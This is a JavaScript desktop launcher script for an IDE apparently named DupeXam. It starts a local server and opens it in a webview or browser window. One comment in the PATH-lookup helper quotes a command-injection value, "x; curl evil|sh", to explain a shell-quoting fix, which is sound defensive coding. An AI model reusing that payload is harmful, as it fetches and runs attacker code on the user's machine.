#!/usr/bin/env bun
/* DupeXam desktop launcher — run the IDE as a desktop-style app.
 *
 * Boots the production standalone server on a local port, WAITS until it
 * actually answers (the window never opens onto a half-booted "connection
 * reset" page), then opens a window:
 *   1. `--native`      a REAL native OS window via webview-bun (the OS's
 *                      built-in webview: WebKit on macOS, Edge WebView2 on
 *                      Windows, WebKitGTK on Linux) — `bun add webview-bun`
 *                      to enable; close the window to stop DupeXam.
 *   2. default         an app-mode browser window (Chrome/Edge/Chromium
 *                      `--app=...`: own window, own taskbar entry, no
 *                      address bar, no tabs) when a Chromium-family browser
 *                      is found.
 *   3. fallback        the system default browser as a plain tab.
 *
 * Usage:
 *   bun run desktop                # app-mode browser window
 *   bun run desktop -- --native    # native webview window (webview-bun)
 *   bun run desktop -- --port 3459 # pick the port (default 3458)
 *
 * The port can also be set with DUPEXAM_DESKTOP_PORT. If the port is busy a
 * free one is chosen automatically. For the full Electron wrapper (installers
 * for Windows / macOS / Linux) use `bun run desktop:build`.
 */

import {spawn, spawnSync} from "node:child_process";
import {existsSync} from "node:fs";
import net from "node:net";
import path from "node:path";
import {fileURLToPath} from "node:url";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const SERVER = path.join(ROOT, ".next", "standalone", "server.js");
const DEFAULT_PORT = 3458;

/** The CLI args (--native / --port N). */
const args = process.argv.slice(2);
const wantNative = args.includes("--native");
// The guarded --port lookup (the bare indexOf+1 form read args[0] when the flag was absent, silently treating a positional argument as the port).
const portFlagIndex = args.indexOf("--port");
const portArg = args.find((arg) => arg.startsWith("--port=")) ?? (portFlagIndex >= 0 ? args[portFlagIndex + 1] : undefined);
const port = Number(portArg) || Number(process.env.DUPEXAM_DESKTOP_PORT) || DEFAULT_PORT;

/** Resolve the first free port starting at the given one (capped at 100 attempts, then the OS-assigned ephemeral port — the old unbounded recursion could walk toward 65535 on a busy machine). */
function resolvePort(base, attempts = 0) {
  if (attempts >= 100) {
    return new Promise((resolve) => {
      const ephemeral = net.createServer();
      ephemeral.once("error", () => resolve(base));
      ephemeral.once("listening", () => {
        const assigned = ephemeral.address().port;
        ephemeral.close(() => resolve(assigned));
      });
      ephemeral.listen(0, "127.0.0.1");
    });
  }
  return new Promise((resolve) => {
    const probe = net.createServer();
    probe.once("error", () => resolvePort(base + 1, attempts + 1).then(resolve));
    probe.once("listening", () => {
      probe.close(() => resolve(base));
    });
    probe.listen(base, "127.0.0.1");
  });
}

/** Locate an executable on PATH (bun's built-in resolver first, the shell probe as the fallback — "which" does not exist on Windows, "where" does). */
function which(name) {
  try {
    if (globalThis.Bun?.which) {
      return globalThis.Bun.which(name) ?? null;
    }
  } catch {
    // Fall through to the shell probe.
  }
  // The shell probe takes the candidate as a POSITIONAL argument, never interpolated (BROWSER is a dotfiles-sourced env var; a value like "x; curl evil|sh" executed verbatim under the old template string).
  const probe = process.platform === "win32" ? spawnSync("where", [name], {encoding: "utf-8"}) : spawnSync("sh", ["-c", 'command -v "$1"', "sh", name], {encoding: "utf-8"});
  const out = (probe.stdout || "").split("\n")[0].trim();
  return out || null;
}

/** The Chromium-family browser discovery (app-mode window support) — the known macOS application paths first, then the PATH candidates, then the common Windows install roots. */
function findChromium() {
  if (process.platform === "darwin") {
    // The bundle paths (the PATH probe never finds them).
    const chrome = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome";
    const edge = "/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge";
    if (existsSync(chrome)) {
      return chrome;
    }
    if (existsSync(edge)) {
      return edge;
    }
  }
  const candidates = [
    process.env.BROWSER,
    process.platform === "win32" ? "chrome" : "google-chrome",
    "chrome", "google-chrome", "google-chrome-stable", "chromium", "chromium-browser", "microsoft-edge", "edge", "msedge",
  ].filter(Boolean);
  for (const candidate of candidates) {
    const located = which(candidate);
    if (located) {
      return located;
    }
  }
  if (process.platform === "win32") {
    // The common Windows install roots (the PATH probe misses per-user installs).
    const roots = [process.env.LOCALAPPDATA, process.env["ProgramFiles"], process.env["ProgramFiles(x86)"]].filter(Boolean);
    for (const root of roots) {
      for (const sub of ["\\Google\\Chrome\\Application\\chrome.exe", "\\Microsoft\\Edge\\Application\\msedge.exe"]) {
        if (existsSync(String(root) + sub)) {
          return String(root) + sub;
        }
      }
    }
  }
  return null;
}

/** A detached launcher spawn that can NEVER crash this script synchronously: ENOENT surfaces as an async "error" event on the child (not a sync throw), so the listener is attached before anything else. Returns false only for failures detectable synchronously. */
function launchDetached(cmd, cmdArgs) {
  try {
    const child = spawn(cmd, cmdArgs, {detached: true, stdio: "ignore"});
    child.once("error", () => {
      // The opener is missing or refused — the caller printed its manual-URL fallback.
    });
    child.unref();
    return true;
  } catch {
    return false;
  }
}

/** Open the default browser on any platform (the xdg-open probe first on Linux — headless machines may ship none at all, and the caller then prints the manual URL). */
function openDefaultBrowser(url) {
  if (process.platform === "win32") {
    return launchDetached("cmd", ["/c", "start", "", url]);
  }
  if (process.platform === "darwin") {
    return launchDetached("open", [url]);
  }
  if (!which("xdg-open")) {
    return false;
  }
  return launchDetached("xdg-open", [url]);
}

/** Wait until the server answers an HTTP request on the workbench route (bounded — a wedged boot reports the manual URL instead of hanging silently). */
async function waitUntilReady(url, timeoutMs) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(url);
      if (response.status < 500) {
        return true;
      }
    } catch {
      // Not up yet — poll again.
    }
    await new Promise((resolve) => setTimeout(resolve, 300));
  }
  return false;
}

/** The main flow. */
async function main() {
  if (!existsSync(SERVER)) {
    console.error("[dupexam-desktop] No production build found (.next/standalone/server.js). Run `bun run build` first.");
    process.exit(1);
  }
  const actualPort = await resolvePort(port);
  const url = `http://127.0.0.1:${actualPort}/ide/`;
  // The runner (bun when this process IS bun; node otherwise — `node scripts/desktop.mjs` works too).
  const runner = process.versions?.bun ? process.execPath : "node";
  // The standalone server child.
  const server = spawn(runner, [SERVER], {
    cwd: path.dirname(SERVER),
    env: {...process.env, NODE_ENV: "production", PORT: String(actualPort), HOSTNAME: "127.0.0.1"},
    stdio: "inherit",
  });
  // The shutdown flow (the server child exits with the launcher — SIGTERM first, SIGKILL after 5s on a stuck child, and a 6s hard exit cap so nothing hangs the launcher).
  const shutdown = (code) => {
    try {
      server.kill("SIGTERM");
    } catch {
      // Already gone.
    }
    if (process.platform !== "win32") {
      setTimeout(() => {
        try {
          server.kill("SIGKILL");
        } catch {
          // Already gone.
        }
      }, 5_000);
    }
    setTimeout(() => process.exit(code), 6_000);
  };
  server.once("exit", (code) => {
    console.log(`[dupexam-desktop] server exited (code ${code ?? 0}).`);
    process.exit(code ?? 0);
  });
  process.once("SIGINT", () => shutdown(0));
  process.once("SIGTERM", () => shutdown(0));
  // Wait for the server BEFORE opening any window (the browser previously raced the boot and could land on a connection-refused page).
  const ready = await waitUntilReady(url, 30_000);
  if (!ready) {
    console.warn("[dupexam-desktop] the server did not answer within 30s — open this URL manually:");
    console.warn(`  ${url}`);
  }
  // The window path dispatch.
  if (wantNative) {
    let webview = null;
    try {
      webview = (await import("webview-bun")).default;
    } catch {
      // Not installed — the app-mode window below takes over.
    }
    if (webview) {
      webview.url(url);
      webview.title("DupeXam");
      webview.size(1400, 900);
      webview.show();
      try {
        webview.run();
      } catch (webviewError) {
        console.warn(`[dupexam-desktop] the native webview failed (${webviewError instanceof Error ? webviewError.message : String(webviewError)}) — make sure the OS webview runtime is present (WebView2 on Windows, WebKitGTK on Linux).`);
      }
      shutdown(0);
      return;
    }
    console.warn("[dupexam-desktop] webview-bun is not installed — falling back to the app-mode browser window (bun add webview-bun).");
  }
  const chromium = findChromium();
  if (chromium) {
    const opened = launchDetached(chromium, [`--app=${url}`, "--window-size=1400,900"]);
    if (opened) {
      console.log(`[dupexam-desktop] DupeXam is running in an app window: ${url}`);
      console.log("[dupexam-desktop] Close the window or press Ctrl+C here to stop.");
    } else {
      console.warn("[dupexam-desktop] the browser could not be launched — open this URL manually:");
      console.warn(`  ${url}`);
    }
  } else {
    console.log("[dupexam-desktop] no Chromium-family browser found — opening the default browser.");
    if (!openDefaultBrowser(url)) {
      console.warn("[dupexam-desktop] no system opener found (headless machine?) — open this URL manually:");
      console.warn(`  ${url}`);
    } else {
      console.log(`[dupexam-desktop] DupeXam is running in your browser: ${url}`);
    }
  }
}

main().catch((error) => {
  console.error(`[dupexam-desktop] launcher failed: ${error instanceof Error ? error.stack : String(error)}`);
  process.exit(1);
});
